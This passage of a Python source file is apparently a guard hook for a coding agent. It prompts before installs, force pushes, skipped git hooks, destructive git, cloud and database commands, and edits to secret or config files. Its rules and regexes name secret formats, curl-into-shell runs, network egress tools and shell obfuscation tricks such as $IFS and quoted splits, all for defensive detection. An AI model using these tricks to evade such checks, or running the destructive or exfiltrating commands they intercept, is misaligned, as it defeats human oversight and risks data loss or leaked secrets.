"""PreToolUse guard for Bash, Monitor, PowerShell, Edit, Write, MultiEdit, NotebookEdit and WebFetch; guard.py imports
this module and runs main(), so Python reuses its cached bytecode instead of compiling it on every tool call.

Monitor and PowerShell carry a shell line in `command`, checked as Bash's is; in PowerShell, `Remove-Item` or an alias
with `-Recurse` and `-Force` also asks (ps_removes()). A NotebookEdit is checked as an Edit of `notebook_path` whose new
text is `new_source`. A WebFetch asks when its URL holds a SECRET match, a long query or a long base64 or hex run
(leaks()), since the fetch sends the URL to its host.

Answers "ask" (never "deny") before a dependency install, update or removal with a package argument
(npm, pnpm, yarn, bun, also run by `corepack`; the PKG table, pip to gem, `python -m pip install`, and `npx -y`),
a whole-project update without one (`pnpm up`, `npm update`, `cargo update`, UPDATE_ALL; a bare `pnpm install`
passes), an `npx <package>` the project does not have (npx_fetches(): npx downloads and runs it, with no prompt in
a tool call),
a force push (--force, -f, a +refspec or remote.<name>.push=+; a --force-with-lease alone passes),
`git commit -n`, a --no-verify, HUSKY=0, LEFTHOOK=0 or SKIP= in a line that runs git or a hook runner (or as a
leading assignment), or core.hooksPath in any form, and before a
command that destroys uncommitted or untracked work: `rm` with both a recursive and a force flag,
`git reset --hard`, `git clean -f` (not a dry run), `git checkout -f`, `git switch --discard-changes`,
`git worktree remove --force`, `git rm -f`, `git stash drop`/`clear`, `find -delete`, and `git checkout` or `git restore` of `.`, `:/` or `*` (an unstage-only restore passes),
each in command position (starts; also past a wrapper such as `caffeinate -i` or `gtimeout 5`, or run by a runner
such as `pnpm exec`, `npx`, `uv run`, `direnv exec .` or `op run --`: exec_positions()), so a mention such as `grep -rn "rm -rf"` passes. Branch
deletion (`git push --delete`, `git push origin :branch`) and `git stash push -f` pass. It also asks before an
infrastructure, data or deploy destroy from the closed INFRA list (`terraform destroy`, `prisma migrate reset`,
`kubectl delete`, `helm delete`, `pulumi destroy`, `cdk destroy`, `prisma db push --force-reset`, `vercel --prod`,
...), in command position or after a runner such as `npx`. Fail-open: anything it cannot parse produces no output and exit 0, so the normal permission
flow applies.

Five more classes, each in command position, so a mention in `grep` or `echo` passes (classes(), drops_data(),
runs_download()): a cloud delete (`aws <service> delete-*`/`terminate-*`, `aws s3 rm --recursive`, `aws s3 rb`,
`gcloud ... delete`, `az ... delete`; an aws dry run passes); a database drop (`psql`, `mysql`, `mariadb` or
`sqlite3` in a line that holds `DROP` or `TRUNCATE` as a word, `redis-cli FLUSHALL`/`FLUSHDB`); a Docker cleanup
(`docker system prune`, `docker volume rm`/`prune`); a publish, merge or remote delete (`npm`/`pnpm`/`yarn publish`,
`cargo publish`, `twine upload`, `gem push`, `gh repo delete`, `gh release create`/`delete`, `gh pr merge`,
`gh pr review --approve`, `gh workflow run`, `gh run rerun`, `gh secret`/`variable` `set`/`delete`, `gh repo edit
--visibility`, a `gh api` DELETE or a write that merges, moves a ref, runs a workflow, approves or changes a secret,
variable or visibility (gh_api()), and a `gh api graphql` merge, approve or ref mutation (gh_mutates()); a
`--dry-run` of npm, pnpm, yarn or cargo passes; `git push --mirror` is a force push); and a downloaded script run
unread (`curl`/`wget` piped into a shell, or inside `$(...)`/`<(...)` handed to a shell or `eval`).

An Edit, Write or MultiEdit asks when its `file_path` is a secret or the agent's own user-level config: a `.env`,
`.envrc`, `.env.*` or `.envrc.*` file (not `.example`, `.sample`, `.template`, `.dist`), anything under `~/.ssh`, `~/.aws`,
`~/.gnupg`, `~/.kube` or `~/.config/gh`, `~/.npmrc`, `~/.pypirc`, `~/.git-credentials`, `~/.docker/config.json`,
`~/.claude.json`, `~/.claude/settings.json`, `~/.claude/settings.local.json`, `~/.claude/CLAUDE.md`,
or anything under `~/.claude/hooks`, `rules`, `agents`, `skills`, `commands`, `plugins` or `output-styles`; the same files under
`$CLAUDE_CONFIG_DIR` when it is set; a shell startup file in the home directory (`~/.zshrc`, `~/.bashrc`, SHELL_RC),
`~/.netrc`, `~/.pgpass`, `~/.azure`, `~/.config/gcloud`, a `*.pem`, and the project's agent config
(`.claude/settings.json`, `.claude/settings.local.json`, `.claude/hooks/`, `.mcp.json`). A file that sets git hooks asks
with its own reason (hook_config(): `.git/config`, `.git/hooks/`, `.husky/`, `.githooks/`, lefthook and pre-commit
configs, `~/.gitconfig`, `~/.config/git/`). A Bash command asks the same way when it writes one of these
(protected_written(): a redirect, a WRITE_BIN operand, `sed -i`, a git write of the path; `chmod` only for hook
config), so `echo K=1 >> .env` and `chmod -x .husky/pre-commit` ask while `cat .env` passes. A change to a test file (TEST_PATH, read relative to the
project: test_file()) asks when it adds skip or focus markers (SKIP_MARK, see skips_added()), a change to a test
runner's config (TEST_CONFIG) when it adds an exclusion (TEST_EXCLUDE: `testPathIgnorePatterns`, `--ignore`, ...),
and so does `rm`/`git rm` of a test file or `mv` of one to `.bak`, `.disabled` or `.skip`. When the hook input's `cwd` is inside a linked git worktree, an Edit, Write or
MultiEdit also asks before a `file_path` in another worktree of the same repository, the main checkout or a
sibling (other_worktree()); a session in the main checkout is never asked for it, and a git-ignored file in the main
checkout's planning location (`docs/plans/`, `TODO.md`, the `Backlog:` paths: plan_file()) passes, since plans exist
only there. The ask log's rule names the scope: `worktree-tracked`, `worktree-ignored` or `worktree-sibling`. From such a worktree a Bash command
asks too when it writes there (worktree_written(): a written operand, a redirect, `cd`, a git write under `git -C`, a
package manager's `-C`/`--dir`/`--prefix`/`--cwd`), and when it adds or takes a stash entry (stashes(): every worktree
shares the stash). A delegate (a subagent, or a parallel-lanes lane in `<root>/.worktrees/<run>/<lane>`) asks before `git
push`, `merge`, `rebase`, `switch` and `gh pr create`/`merge` (delegate_git()). A write into the knowledge vault
(the path notices.py reads, never one from the project) asks when its new text matches SECRET (vault_secret()).

A project can add questions, never remove one: `.claude/developer-os-guard.json` at the project root (the git
top level above `cwd`) holds `{"ask": [{"command": ["make", "deploy"]}, {"path": "infra/prod/**"}]}`, literal
command word prefixes and path globs only (project_rules()). A hit asks with one fixed reason, so no text of the
repository reaches the model; a file that is malformed in any way adds nothing. Editing that file asks too.

The user can quiet a rule they approve every time: `developer-os-guard.json` in the user-level config directory
(`$CLAUDE_CONFIG_DIR`, else `~/.claude`; never a project's file) holds `{"quiet": ["gh-pr-merge"]}`, rule names from
the ask log or REASONS keys (quiet(), loud()). A quieted hit is skipped and the checks go on, so a later hit in the same
command still asks. The asks for protected, rules and hooks files (the quiet file is one) and the slow ask cannot be
quieted; a malformed file or a symlink quiets nothing.

Every ask is appended to `${CLAUDE_PLUGIN_DATA}/guard/asks.jsonl` (log()): time, reason key, rule name, tool, and
a hash of the session id, never the command or the path. The ask is printed first; a log that cannot be written
changes nothing. A crash is logged by _devos.crashed() to `${CLAUDE_PLUGIN_DATA}/errors.jsonl` (exception class and
file:line only), and DEVELOPER_OS_HOOK_TRACE=1 prints the traceback.

Inside the read-only agents (code-reviewer, database-reviewer, dependency-upgrader, infra-reviewer,
performance-engineer, scout, security-auditor; `agent_type` is `developer-os:<name>`) a Bash call also asks when it writes: a
file-changing binary (unless every path it writes is in a temp directory, TEMP plus the session's own `$TMPDIR`:
session_temp(); `patch` always) or `sed -i` in command
position, a git command in command position that changes state or writes an output file, `gh pr checkout`, a formatter or test run that rewrites files
(`--write`, `--fix`, `--update-snapshots`, `-u` next to a test runner), or a redirect to anything but
`/dev/null`, the standard streams or a temp directory. A redirect inside quotes (`awk '$1>3'`,
`grep "<a>" f`, `python3 -c "print(1>2)"`) is not one, unless the shell runs the quoted text
(`sh -c "..."`, `eval "..."`, `"$(...)"`). `chmod`, `chown` and `chgrp` write too. A read-only agent's Bash call
also asks when it sends data off the machine or acts on GitHub (egress()): a `gh` subcommand other than a read
(`view`, `list`, `diff`, `status`, `checks`, `search`, ...), a `gh api` request other than GET or with `--input`, a
`gh api graphql` mutation, curl with a body, form, upload or non-GET method, a curl or wget download into the tree,
`nc`, `scp`, `rsync`, `ssh` and the other NET_SEND commands, `git send-email`, or a curl or wget URL that leaks().

Inside the writer agents (docs-writer, implementer, qa-expert: WRITERS) a Bash call asks on what moves HEAD, changes
the index, the working tree or refs, or rewrites files through a tool (rewrites(): a git write, `gh pr checkout`,
FIX_FLAGS); their own redirects and file writes pass, and so do implementer's `git add` of explicit paths and `git
commit` without `-a` (WRITER_GIT, whole_tree()). Their Edit, Write, MultiEdit or NotebookEdit asks outside their role (out_of_scope()):
docs-writer outside documentation or on CLAUDE.md or AGENTS.md, qa-expert outside tests, implementer on CLAUDE.md or
AGENTS.md.

A `git commit` that passes every check gets no decision, only a short `additionalContext` (COMMIT) pointing back to
the core rule on the fast check, which fades in a long session; the rule's text is not repeated.

Quotes are stripped before matching, so `sh -c "pnpm add zod"` asks. Install and push words count in command
position (scan()), so a mention such as `grep -rn "npm install" docs` or `echo "pnpm add zod"` passes, unless the
line holds a shell, an interpreter, a remote or another command that may run text as code (feeds(): `echo "pnpm add
zod" | sh`, `ssh host "npm i x"`), where every word counts. A newline inside quotes does not end a command (joined()).
Text the shell never runs is taken out first (messages()): a quoted commit message (`-m "..."`, or `-m "$(cat <<'EOF'
... EOF\\n)"`), the quoted text options of `git tag`, `stash`, `merge`, `log`, `notes` and `gh pr`, `issue`,
`release` (`--title`, `--body`, `--notes`, `--grep`), and the body of a quoted-delimiter heredoc when every command in
the line is inert (bodies(): `cat`, `tee`, `git`, `gh` without `api`, ...; `bash <<'EOF'` or `psql <<'EOF'` keeps it).
An extra prompt costs one click; a missed install rewrites the lockfile.
"""
import json
import os
import re
import sys
import time

REASONS = {
    "cloud": "This deletes cloud resources that git cannot bring back; list them first (describe, ls), name one resource, or use the tool's dry run (--dryrun, --dry-run).",
    "data": "This drops or empties database data; take a backup first, or run it against a named scratch database.",
    "containers": "This removes Docker volumes or unused data of every project on this machine; list first (docker volume ls, docker system df) and name one volume.",
    "publish": "This publishes, merges or deletes on a registry or remote, where it cannot be taken back; use --dry-run where the tool has one, or leave the step to the user.",
    "remote-code": "This runs a downloaded script that nobody has read; download it to a file, read it, then run it.",
    "npx": "npx downloads and runs this package, which the project does not have, with no prompt in a tool call; add it as a dependency first, or run `npx --no <bin>` to fail instead.",
    "worktree": "This writes into another worktree of this repository (the main checkout or a sibling); write inside your own worktree.",
    "rules": "This file holds the project's guard rules; change it only on your request.",
    "project": "This project asks before this command or path.",
    "slow": "This command is too long for the guard to check in time; read it before running it.",
    "install": "Dependency install, update or removal rewrites dependencies and the lockfile.",
    "push": "Force push can overwrite others' commits; use --force-with-lease alone.",
    "pushdefault": "This pushes to a default branch (main, master, development, dev), which others build on and deploy from; push a feature branch and open a pull request.",
    "destroy": "This deletes files outside a temp directory or discards uncommitted work; git cannot bring back uncommitted changes or untracked files.",
    "protected": "This file holds secrets, your user-level agent or shell config, or the project's agent config; edit it only on your request.",
    "hooks": "This file sets which git hooks run or what they do (git config, a hook script, husky, lefthook, pre-commit); change it only on your request.",
    "stash": "Every worktree of this repository shares one stash, so its top entry may be another session's; commit on your branch, or compare with git show HEAD:<path>.",
    "delegate": "A delegate (a subagent or a parallel lane) leaves push, merge, rebase, branch switches and pull requests to the orchestrating session; commit in your worktree and report.",
    "readonly": "This agent is read-only, and this command writes files or changes git state.",
    "egress": "This agent is read-only, and this command sends data off this machine or acts on GitHub (a comment, review, close, request body or upload); leave it to the main session.",
    "agentgit": "This agent runs only read-only git (implementer: also add and commit, with explicit paths) and rewrites no files through a tool, and this command moves HEAD, changes the index, the working tree or refs, or rewrites files (--write, --fix, -u); the caller may be mid-integration in this checkout.",
    "scope": "This agent edits only its own kind of file (docs-writer: documentation, not CLAUDE.md or AGENTS.md; qa-expert: tests; implementer: anything but CLAUDE.md or AGENTS.md), and this path is outside it; confirm the prompt asked for it.",
    "noverify": "This skips the repository's git hooks (--no-verify, commit -n, HUSKY=0, LEFTHOOK=0, SKIP=, core.hooksPath).",
    "infra": "This destroys infrastructure or data, or deploys to production; git cannot bring it back.",
    "tests": "This skips, focuses or removes a test; do not delete or skip tests to make a build pass.",
    "vault": "This writes what looks like a secret (a key, token, password or credential URL) into the knowledge vault; redact it first.",
    "exfil": "This URL carries what looks like a secret or encoded data (a key, a long query, a base64 or hex run), and the fetch sends it to that host; check what it holds first.",
}
# The secret patterns for vault writes, and brain-capture's step 5 scan: plugin/skills/brain-capture/secret_scan.py
# and session-retro/harvest.py parse this definition from this file's text, so keep it one `SECRET = re.compile(` of
# raw r"..." literals with optional re.<FLAG> flags (tests/brain-secret-scan.test.sh). A backstop for its redaction,
# not a complete list. The scan prints the first 4 characters of each match, so a new alternative starts with a fixed
# prefix (`Bearer`, `glpat-`), not with secret characters. The credential URL's parts are bounded, so a long run of
# colons cannot backtrack past the hook timeout. A `key: value` or JSON `"key": "value"` counts only with a value of
# 8 or more characters holding a letter and a digit, so prose (`the token: see below`, `max_tokens: 100000`) and
# `[REDACTED]` pass.
SECRET = re.compile(r"-----BEGIN|A[KS]IA[0-9A-Z]{16}|gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{22,}"
                    r"|glpat-[A-Za-z0-9_-]{20,}|npm_[A-Za-z0-9]{36}|whsec_[A-Za-z0-9+/=]{20,}|sk-[A-Za-z0-9_-]{20,}"
                    r"|[sr]k_(live|test)_[A-Za-z0-9]{16,}|AIza[0-9A-Za-z_-]{35}|eyJ[A-Za-z0-9_-]{10,}\.eyJ|xox[baprs]-"
                    r"|hooks\.slack\.com/services/T[A-Za-z0-9]+/|[Bb]earer[ \t]+[A-Za-z0-9._~+/-]{20,}"
                    r"|://[^/\s:]{1,256}:[^@\s]{1,256}@|(password|passwd|secret|token|api_?key|PASSWORD|SECRET|TOKEN|API_KEY)\s*=\s*\"?[^\]\s\"\[]{6,}"
                    r"|(?i:password|passwd|secret|token|api_?key)[\"']?[ \t]*:[ \t]*[\"']?"
                    r"(?=[^\s\"',\]\[]{0,256}[0-9])(?=[^\s\"',\]\[]{0,256}[A-Za-z])[^\s\"',\]\[]{8,}")
INSTALL = {"i", "in", "ins", "inst", "insta", "instal", "install", "isnt", "isnta", "isntal", "isntall", "it", "add", "a",
           "update", "up", "upgrade", "remove", "rm", "uninstall", "un"}
COMMIT = "Run the fast check first if you have not (core rules)."
READ_ONLY = {"code-reviewer", "database-reviewer", "dependency-upgrader", "infra-reviewer", "performance-engineer", "scout",
             "security-auditor"}
# Agents with Edit and Write whose prompts allow only read-only git (implementer: also WRITER_GIT, as it commits in its
# worktree); their edits are scoped by out_of_scope().
WRITERS = {"docs-writer", "implementer", "qa-expert"}
# Git writes a WRITERS agent runs without a question: implementer stages explicit paths and commits.
WRITER_GIT = {"implementer": {"add", "commit"}}
# `git add` operands that stage the whole tree rather than explicit paths.
ADD_ALL = {"-A", "--all", ".", ":/", "*", "--no-ignore-removal", "-u", "--update"}
GIT_WRITE = {"add", "am", "apply", "checkout", "cherry-pick", "clean", "clone", "commit", "gc", "init", "merge",
             "mv", "prune", "pull", "push", "rebase", "reset", "restore", "revert", "rm", "sparse-checkout",
             "switch", "update-ref"}
WRITE_BIN = {"tee", "rm", "mv", "cp", "install", "ln", "truncate", "touch", "mkdir", "dd", "unlink", "rmdir", "patch",
             "chmod", "chown", "chgrp"}
# A word after one of these (and its options) is a command name, as is the first word of a segment.
PRECMD = {"builtin", "sudo", "doas", "xargs", "command", "nohup", "time", "timeout", "nice", "ionice", "stdbuf", "exec", "env",
          "eval", "watch", "setsid", "flock", "strace", "unshare", "chroot", "busybox", "parallel", "-exec", "-execdir",
          "caffeinate", "gtimeout", "gnice", "gstdbuf"}
# PRECMD words whose first non-option word is a value, not the command (`timeout 5 rm`, `flock /tmp/l rm`).
POSITIONAL = {"timeout", "gtimeout", "flock", "chroot"}
# Shell keywords that start a command; a keyword only in command position (`grep -rn do rm` is no command).
KEYWORDS = {"if", "then", "else", "elif", "while", "until", "do", "!"}
# A shell (or `su`) before `-c` or a cluster with c (`-lc`, `-cl`): the next word is the script it runs.
SHELL = r"(^|/)((ba|z|da|k)?sh|su)$"
# Options of a PRECMD word that take a value: the word after one is not the command.
PRE_VALUE = {"sudo": {"-u", "-g", "-h", "-p", "-C", "-D", "-U", "-r", "-t"}, "doas": {"-u", "-C"},
             "xargs": {"-n", "-I", "-P", "-L", "-d", "-s", "-E", "-a"}, "env": {"-u", "-C", "-S"},
             "timeout": {"-s", "-k", "--signal", "--kill-after"}, "nice": {"-n", "--adjustment"},
             "stdbuf": {"-i", "-o", "-e"}, "ionice": {"-c", "-n", "-p"}, "watch": {"-n", "--interval"},
             "strace": {"-o", "-e", "-p", "-s", "-u"}, "exec": {"-a"}, "flock": {"-w", "-E"}, "caffeinate": {"-t", "-w"}}
# The Homebrew coreutils names (`gtimeout`) take the options of the GNU command they stand for.
PRE_VALUE.update(gtimeout=PRE_VALUE["timeout"], gnice=PRE_VALUE["nice"], gstdbuf=PRE_VALUE["stdbuf"])
# Flags that make a formatter, linter or test runner rewrite files (`prettier --write`, `eslint --fix`).
FIX_FLAGS = {"--write", "--fix", "--update-snapshots", "--updateSnapshot"}
TEST_RUNNERS = {"test", "jest", "vitest", "playwright"}
# A view reads `$TMPDIR` as `TMPDIR`. ponytail: a relative directory literally named TMPDIR also counts as temp.
TEMP = ("/tmp/", "/private/tmp/", "/var/folders/", "TMPDIR/")


def session_temp():
    """The session's own `$TMPDIR` as written and resolved, each ending in `/`, when it is absolute and covers
    neither the home directory nor the working directory: a TMPDIR of `/` or `$HOME` would make every path scratch."""
    t = os.environ.get("TMPDIR") or ""
    if not os.path.isabs(t):
        return ()
    here = (os.path.expanduser("~"), os.getcwd())
    inside = [os.path.normpath(p) + "/" for p in here] + [os.path.realpath(p) + "/" for p in here]
    dirs = {os.path.normpath(t).rstrip("/") + "/", os.path.realpath(t).rstrip("/") + "/"}
    return tuple(d for d in dirs if d != "/" and not any(p.startswith(d) for p in inside))


try:
    TEMP += session_temp()
except Exception:  # a working directory that is gone: the fixed list stays
    pass
WHOLE_TREE = (".", "./", ":/", "*")
PM_VALUE = {"--filter", "-F", "--prefix", "--dir", "-C"}
# `git fetch` options whose value is the next word, so it is neither the remote nor a refspec.
FETCH_VALUE = {"--depth", "--deepen", "--shallow-since", "--shallow-exclude", "-j", "--jobs", "--negotiation-tip",
               "--server-option", "-o", "--upload-pack", "--refmap", "--recurse-submodules-default", "--filter"}


def command(raw):
    """tool_input.command, still JSON-escaped; an escaped \\"command\\" inside another value cannot match."""
    text = raw.replace("\n", " ").replace("\r", " ")
    if not re.search(r"\{.*\}", text):
        return ""
    m = re.match(r'.*"command"\s*:\s*"((?:[^"\\]|\\.)*)"', text)
    return m.group(1) if m else ""


def view(cmd, newline, quotes_to_space=False, join_commas=False, shell_ws=False):
    """JSON-unescape, then delete every backslash and `$`, and either delete quotes (so `np""m`, `\\git`,
    `-\\-force` and `$'-f'` read as the word the shell runs) or turn them into spaces (so a quoted value
    such as `alias.p='push -f'` keeps its words apart). Braces go and commas split words, so a brace
    expansion such as `{-f,}` shows the words it expands to; join_commas drops commas, so `-{,f}` reads `-f`.
    First `$IFS` and any `${IFS...}` become a space, `${X:-word}` its word, the positional parameters
    `$1`-`$9`, `$@` and `$*` (empty in a tool call) nothing, and `\\x66` or `\\146` inside `$'...'` its
    character, so `npm${IFS}i`, `npm$IFS$9i`, `np${X:-m}` and `$'-\\x66'` read `npm i`, `npm i`, `npm` and `-f`."""
    s = re.sub(r"\$\{IFS[^}]*\}|\$IFS", " ", cmd)
    s = re.sub(r"\$\{\w+:?[-+=?]([^}]*)\}", r"\1", s)
    s = re.sub(r"\$(?:[1-9@*]|\{[1-9@*]\})", "", s)
    s = re.sub(r"\$'[^']*'", lambda m: re.sub(r"\\\\(?:x([0-9a-fA-F]{1,2})|([0-7]{1,3}))",
               lambda e: chr(int(e.group(1), 16) if e.group(1) else int(e.group(2), 8)), m.group(0)), s)
    # One pass over the JSON escape pairs, so the shell's `\rm` (JSON `\\rm`) is not read as `\r` + `m`.
    # With shell_ws, the shell's own `\n`, `\r`, `\t` (JSON `\\n`) also break or space, as `$'ls\nrm'`,
    # `printf 'ls\nrm' | sh` or `eval` would run them; the caller checks both readings.
    esc = {None: " ", "n": newline, "r": " ", "t": " "}  # None: a backslash-newline continuation
    s = re.sub(r"(\\\\\\n)|\\\\([nrt])|\\(.)", lambda m: " " if m.group(1) else (
        (esc[m.group(2)] if shell_ws else m.group(0)) if m.group(2) else esc.get(m.group(3), m.group(0))), s)
    s = re.sub("[\"']", " " if quotes_to_space else "", s)
    s = re.sub(r"[\\${}]", "", s)
    return s.replace(",", "" if join_commas else " ")


def short(x, c):
    """A short-flag cluster such as `-fdx` that contains the letter c."""
    return re.fullmatch(r"-[a-zA-Z]*%s[a-zA-Z]*" % c, x) is not None


def starts(words):
    """Indices of the words in command position: the first word of a segment, a word after a PRECMD word
    that is itself in command position (`-exec` anywhere; matched by its name, so `/usr/bin/env` counts,
    and `echo watch rm` is no command) and its options (past the value of a PRE_VALUE option:
    `sudo -u x rm`; past the first operand of a POSITIONAL word, `timeout 5 -- rm`;
    `command -v` only looks a name up), after a keyword in command position (`then rm`), after a shell's
    `-c` (`sh -c "rm -rf x"` once quotes are dropped), or after a leading `NAME=value`. A word anywhere
    else is an argument, so a mention (`grep -rn "git add"`, `-m "rm -rf"`) is not a command."""
    out, at, pre, value, shell = [], False, None, False, False
    for i, x in enumerate(words):
        here = at or i == 0
        if here:
            out.append(i)
        if value:  # an option's value, or the command when a view dropped it (`xargs -I{} rm`); either may come next
            value = False
        elif (x.rsplit("/", 1)[-1] in PRECMD and (here or x in ("-exec", "-execdir"))) or (here and x in KEYWORDS) or (
                shell and re.fullmatch(r"-[a-zA-Z]*c[a-zA-Z]*", x)):
            at, pre = True, x.rsplit("/", 1)[-1]
        elif here and pre and x.startswith("-"):
            at = not (pre == "command" and x in ("-v", "-V"))
            value, pre = x in PRE_VALUE.get(pre, ()), pre if at else None
        elif here and pre in POSITIONAL:
            pre = "-"  # the operand is taken; a `--` may still follow
        else:
            at, pre = here and re.fullmatch(r"[A-Za-z_]\w*=.*", x) is not None, None
        shell = shell or re.search(SHELL, x) is not None  # a shell word before a later `-c`
    return out


def long(x, name):
    """`x` is `name` or a prefix of it git (or GNU rm) accepts as an abbreviation (`--ha` for `--hard`)."""
    return len(x) >= 4 and name.startswith(x)


def git_subs(words, pos=None, where=False):
    """(subcommand, the words after it) for each `git` in a segment, past its global options; with pos,
    only a `git` at one of those indices. With where, (subcommand, words, the `-C` directories in order)."""
    for i, w in enumerate(words):
        if (pos is not None and i not in pos) or not re.search(r"(^|/)git$", w):
            continue
        j, dirs = i + 1, []  # by index: slicing per option is quadratic on `git -c a=b -c a=b ...`
        while j < len(words) and words[j].startswith("-"):
            if words[j] == "-C" and j + 1 < len(words):
                dirs.append(words[j + 1])
            j += 2 if words[j] in ("-C", "-c", "--git-dir", "--work-tree", "--namespace") else 1
        if j < len(words):
            yield (words[j], words[j + 1:], dirs) if where else (words[j], words[j + 1:])


def destroys(words, pos=None):
    """`git reset --hard`, a forced `git clean` that is not a dry run, `git checkout` of the whole tree or
    with `-f`, `git switch -f`/`--discard-changes`, `git restore` of the whole tree unless it only
    unstages (`--staged` without `--worktree`), `git rm -f`, `git stash drop`/`clear`, or `find ... -delete`;
    each in command position. pos is starts(words) when the caller has it already, here and in the checks below."""
    pos = starts(words) if pos is None else pos
    for sub, rest in git_subs(words, pos):
        whole = any(x in WHOLE_TREE for x in rest)
        force = any(long(x, "--force") or short(x, "f") for x in rest)
        if sub == "reset" and any(long(x, "--hard") for x in rest):
            return True
        if sub == "clean" and force and not any(long(x, "--dry-run") or short(x, "n") for x in rest):
            return True
        if sub == "checkout" and (whole or force):
            return True
        if sub == "switch" and (force or any(long(x, "--discard-changes") for x in rest)):
            return True
        if sub == "rm" and force:  # `-f` removes files with uncommitted changes
            return True
        if sub == "stash" and rest[:1] in (["drop"], ["clear"]):
            return True
        if sub == "worktree" and rest[:1] == ["remove"] and force:
            return True
        if sub == "restore" and whole:
            staged = any(x == "--staged" or short(x, "S") for x in rest)
            worktree = any(long(x, "--worktree") or short(x, "W") for x in rest)
            if worktree or not staged:
                return True
    return any(re.search(r"(^|/)find$", words[i]) for i in pos) and "-delete" in words


# Other package managers: (manager, its subcommand words); a non-dash word after them is a package.
PKG = [("pip", ("install",)), ("pip3", ("install",)), ("uv", ("add",)), ("uv", ("pip", "install")),
       ("poetry", ("add",)), ("cargo", ("add",)), ("cargo", ("install",)), ("go", ("get",)),
       ("go", ("install",)), ("composer", ("require",)), ("bundle", ("add",)), ("gem", ("install",))]
# Option values that name a requirements or constraints file, not a package.
PKG_VALUE = {"-r", "--requirement", "-c", "--constraint"}
# Managers whose update rewrites the lockfile with or without a package (`cargo update`, `poetry update`).
UPDATE_ALL = {"poetry", "cargo", "composer", "bundle"}
# npm, pnpm, yarn and bun subcommands that update every dependency when no package follows (`pnpm up`).
PM_UPDATE = {"update", "up", "upgrade"}


def project_only(pkgs):
    """Every operand is the project itself (`.`, `./`, `.[dev]`): pip installs what its own manifest lists."""
    return all(LOCAL_PROJECT.fullmatch(p) for p in pkgs)


# The project directory as a pip operand, with extras: `pip install -e .`, `pip install ".[dev]"`.
LOCAL_PROJECT = re.compile(r"\.(\[[\w,.-]*\])?/?")


def installs(words, pos=None):
    """The ask-log rule for a PKG manager with its subcommand and a package (`install`; the project itself, `pip
    install -e .`, is none), an UPDATE_ALL manager's `update` (`install-update`), or `npx -y`/`--yes` with a package
    (`install`), in command position; None otherwise."""
    for i in starts(words) if pos is None else pos:
        name, rest = words[i].rsplit("/", 1)[-1], words[i + 1:]
        ops = [x for k, x in enumerate(rest) if not x.startswith("-") and (k == 0 or rest[k - 1] not in PKG_VALUE)]
        if name == "npx" and ops and any(x in ("-y", "--yes") for x in rest):
            return "install"
        if name in UPDATE_ALL and ops[:1] == ["update"]:
            return "install-update"
        if any(name == m and tuple(ops[:len(s)]) == s and len(ops) > len(s) and not project_only(ops[len(s):])
               for m, s in PKG):
            return "install"
        if re.fullmatch(r"python[\d.]*", name):
            # Interpreter options before -m, up to `--`. In a short-option cluster the first m, X or W decides:
            # m takes the rest as its module (`-Im pip`, `-mpip`), X and W take it as their value, or the next word.
            j, mod = 0, None
            while j < len(rest) and rest[j].startswith("-") and rest[j] != "--":
                opt = re.fullmatch(r"-[A-Za-z]*?([mXW])(\S*)", rest[j])
                if opt and opt.group(1) == "m":
                    mod = opt
                    break
                j += 2 if opt and not opt.group(2) else 1
            if mod:
                sub = ([mod.group(2)] if mod.group(2) else []) + rest[j + 1:]
                ops = [x for k, x in enumerate(sub) if not x.startswith("-") and (k == 0 or sub[k - 1] not in PKG_VALUE)]
                if ops[:1] in (["pip"], ["pip3"]) and ops[1:2] == ["install"] and len(ops) > 2 and not project_only(ops[2:]):
                    return "install"
    return None


# (command, subcommand words in a row among its non-dash words, flags of which one must be present or None).
INFRA = [(t, s, f) for t in ("terraform", "tofu") for s, f in (
    (("destroy",), None), (("apply",), {"-auto-approve", "--auto-approve"}), (("state", "rm"), None))] + [
    ("prisma", ("migrate", "reset"), None), ("supabase", ("db", "reset"), None), ("drizzle-kit", ("push",), {"--force"}),
    ("artisan", ("migrate:fresh",), None), ("artisan", ("migrate:reset",), None), ("artisan", ("db:wipe",), None),
    ("rails", ("db:drop",), None), ("rails", ("db:reset",), None), ("dropdb", (), None),
    ("docker", ("compose", "down"), {"-v", "--volumes"}), ("docker-compose", ("down",), {"-v", "--volumes"}),
    ("kubectl", ("delete",), None), ("helm", ("uninstall",), None), ("helm", ("delete",), None), ("vercel", (), {"--prod"}),
    ("pulumi", ("destroy",), None), ("pulumi", ("down",), None), ("cdk", ("destroy",), None),
    ("prisma", ("db", "push"), {"--force-reset"})]
# Words that run the next word as the command (`npx prisma`, `pnpm exec prisma`, `php artisan`, `bundle exec rails`).
RUNNERS = {"npx", "bunx", "pnpx", "pnpm", "yarn", "bun", "php", "bundle", "exec", "dlx"}
# Options whose value is the next word, so it does not split a subcommand (`docker compose -f a.yml down`).
INFRA_VALUE = {"-f", "--file", "-p", "--project-name", "--project-directory", "--env-file", "--profile", "-c",
               "--context", "-H", "--host"}


def infra(words, pos=None):
    """A command from INFRA in command position, also after RUNNERS."""
    for i in starts(words) if pos is None else pos:
        while i < len(words) and words[i].rsplit("/", 1)[-1] in RUNNERS:
            i += 1
            while i < len(words) and words[i].startswith("-"):
                i += 1
        if i >= len(words):
            continue
        name, rest = words[i].rsplit("/", 1)[-1], words[i + 1:]
        ops = [x for k, x in enumerate(rest) if not x.startswith("-") and (k == 0 or rest[k - 1] not in INFRA_VALUE)]
        flags = {x.split("=")[0] for x in rest if x.startswith("-")}
        for cmd, sub, need in INFRA:
            n = len(sub)
            if name == cmd and any(tuple(ops[k:k + n]) == sub for k in range(len(ops) - n + 1)) and (need is None or need & flags):
                return True
    return False


# Closed table: (command, the first operand words, REASONS key, rule name for the ask log). The words are a prefix
# of the operands, past option values (CLI_VALUE), so `gh pr list --search merge` is no merge.
CLASSES = [
    ("docker", ("system", "prune"), "containers", "docker-system-prune"),
    ("docker", ("volume", "rm"), "containers", "docker-volume-rm"),
    ("docker", ("volume", "remove"), "containers", "docker-volume-rm"),
    ("docker", ("volume", "prune"), "containers", "docker-volume-prune"),
    ("npm", ("publish",), "publish", "npm-publish"), ("pnpm", ("publish",), "publish", "npm-publish"),
    ("yarn", ("publish",), "publish", "npm-publish"), ("yarn", ("npm", "publish"), "publish", "npm-publish"),
    ("cargo", ("publish",), "publish", "cargo-publish"), ("twine", ("upload",), "publish", "twine-upload"),
    ("gem", ("push",), "publish", "gem-push"), ("gh", ("repo", "delete"), "publish", "gh-repo-delete"),
    ("gh", ("release", "create"), "publish", "gh-release-create"),
